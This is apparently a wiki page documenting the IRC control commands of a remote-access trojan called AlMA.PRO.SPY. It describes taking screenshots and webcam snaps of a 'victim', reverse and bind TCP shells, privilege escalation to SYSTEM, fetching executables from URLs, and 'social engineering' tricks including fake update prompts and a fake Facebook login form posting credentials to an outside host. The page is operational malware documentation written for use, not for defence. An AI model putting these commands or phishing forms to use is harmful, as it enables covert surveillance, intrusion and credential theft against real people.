There are several commands on **IRC** that can be executed on both, private chat and channel chat.  
But there are few commands that are only on private chat, and those are `gs` and `rjc`. Soon enough `help` command will be included.
# Common Commands  
The common commands are:  
1. ss: Set Settings. This will tell the bot to set the setting name in the first parameter to the value in the second parameter.  [Ex: ss server http(s)://NewHost]  
2. mmo: Make Me Owner: Sometimes a bot comes to the channel before you do (in case channel is not registered), and it becomes the channel owner. This command tells the bot to make you owner. This command has no parameters.  
3. kuo: Kick User Out: Obviously kick someone out 0.0 This command takes one parameter, the user's nickname. [Ex: kuo BOTID] <== kicks itself if given the nick!  
4. cts: Connect To Server: This tells the bot to connect to the server. This one holds the IRC thread busy until connected or failed, which might take more than the maximum timeout of the server connected on, and bot gets disconnected. Don't worry it connects back automatically.  
5. unrar: A direct URL on which `unrar` executable can be found. Take a URL as parameter. [Ex: unrar http(s)://somehost/unrar.exe]  
6. unrar3: A direct URL on which `unrar3` dll can be found. Take a URL as parameter. [Ex: unrar3 http(s)://somehost/unrar3.dll]  
7. dss: Desktop Screen-Shot: This one needs no explanation nor parameters.  
8. wcs: Web-Cam Snap: Currently takes no parameters, but aiming on the **TWO** webcams devices.  
9. btcp: Bind TCP: A command to try and bind a `port` on the victim's device. Takes only port as parameter to try it publicaly or (-l) as the first parameter and the `port` as the second to try it locally. [Ex: btcp 55]/[Ex: btcp -l 55]  
10. rtcp: Reverse TCP: Takes one parameter HOST|PORT. Notice we use (|) mark not (:). [Ex: rtcp somehost|55]  
11. id: The user name and computer name that the bot is running on.  
12. ch: Check Higher: Check if the bot has **ADMIN** privileges.  
13. canh: Can Higher: Check if the bot can get higher.  
14. gh: Get Higher: Get higher than this level of privileges. Goes up to SYSTEM.  
15. sev: Social Engineer Vitim: Play some trick on the victim to make him/her do something foolishly =P It takes **TWO** parameters, the first is the *trick* number and the second is the content (in some tricks, content is not used).  
This command comes with `home made tricks`. And they're as follows:  
- MSGBOX: Shows a message to the user. [Ex: sev 1 Hello ther ^^ How are you? Could you please give me your password? Thank you ^^]. I know you'll play it better than I do :|  
- UpdateMSGBOX: A home made trick that shows a message saying windows needs updating  
- ErrorMSGBox: A home made trick that shows a message saying `Unknown error` and opens `GOOGLE` search for that error!  
- BlueScreenOfDeath: This one needs no explanation but one thing to markdown, it needs **ADMIN**!  
- FakeWebsitePage: This trick is a great one. Opens a web page in the default browser containing the parameter `content` in the format: TITLE|BODY. [Ex: sev 5 `You need to login first - Facebook|<form action="http://somewebsite/facebook-login.php" method="post"><input type="Text" name="user" placeholder="Username"><BR><input type="password" name="pass" placeholder="Password"><BR><input type="submit" value="Click here to login" name="submit"></form>`]. Not short yeah? :|  
- FakeBrowserUpdate: This one is my favorite (AlMA PRO LEADER is speaking). This one checks for any running browser and shows a message to the user that the browser needs updating `Please allow any further operations.`. I've seen someone falling for it :') And by the way it doesn't close the browser :| (How the hell did it trick him? :|)  
# Non-Common Commands
Now those are very few, three to be specific:
1. gs: Get Setting: This one tells the bot to fetch the setting name sent as the only parameter and send it to you. [Ex: gs server ==> response: Setting (server) is set to http(s)://host]  
2. rjc: ReJoin Channel: If the bot is kicked or some error happened and the bot never came back to the channel automatically, this command tells it to come back.  
3. help: This is easy to guess.  
# Master Nick Commands
This nickname has more commands than the [IRC bot](https://github.com/almapro/AlMA.PRO.SPY/wiki/IRC-Bot) does.  
At the moment, none are present.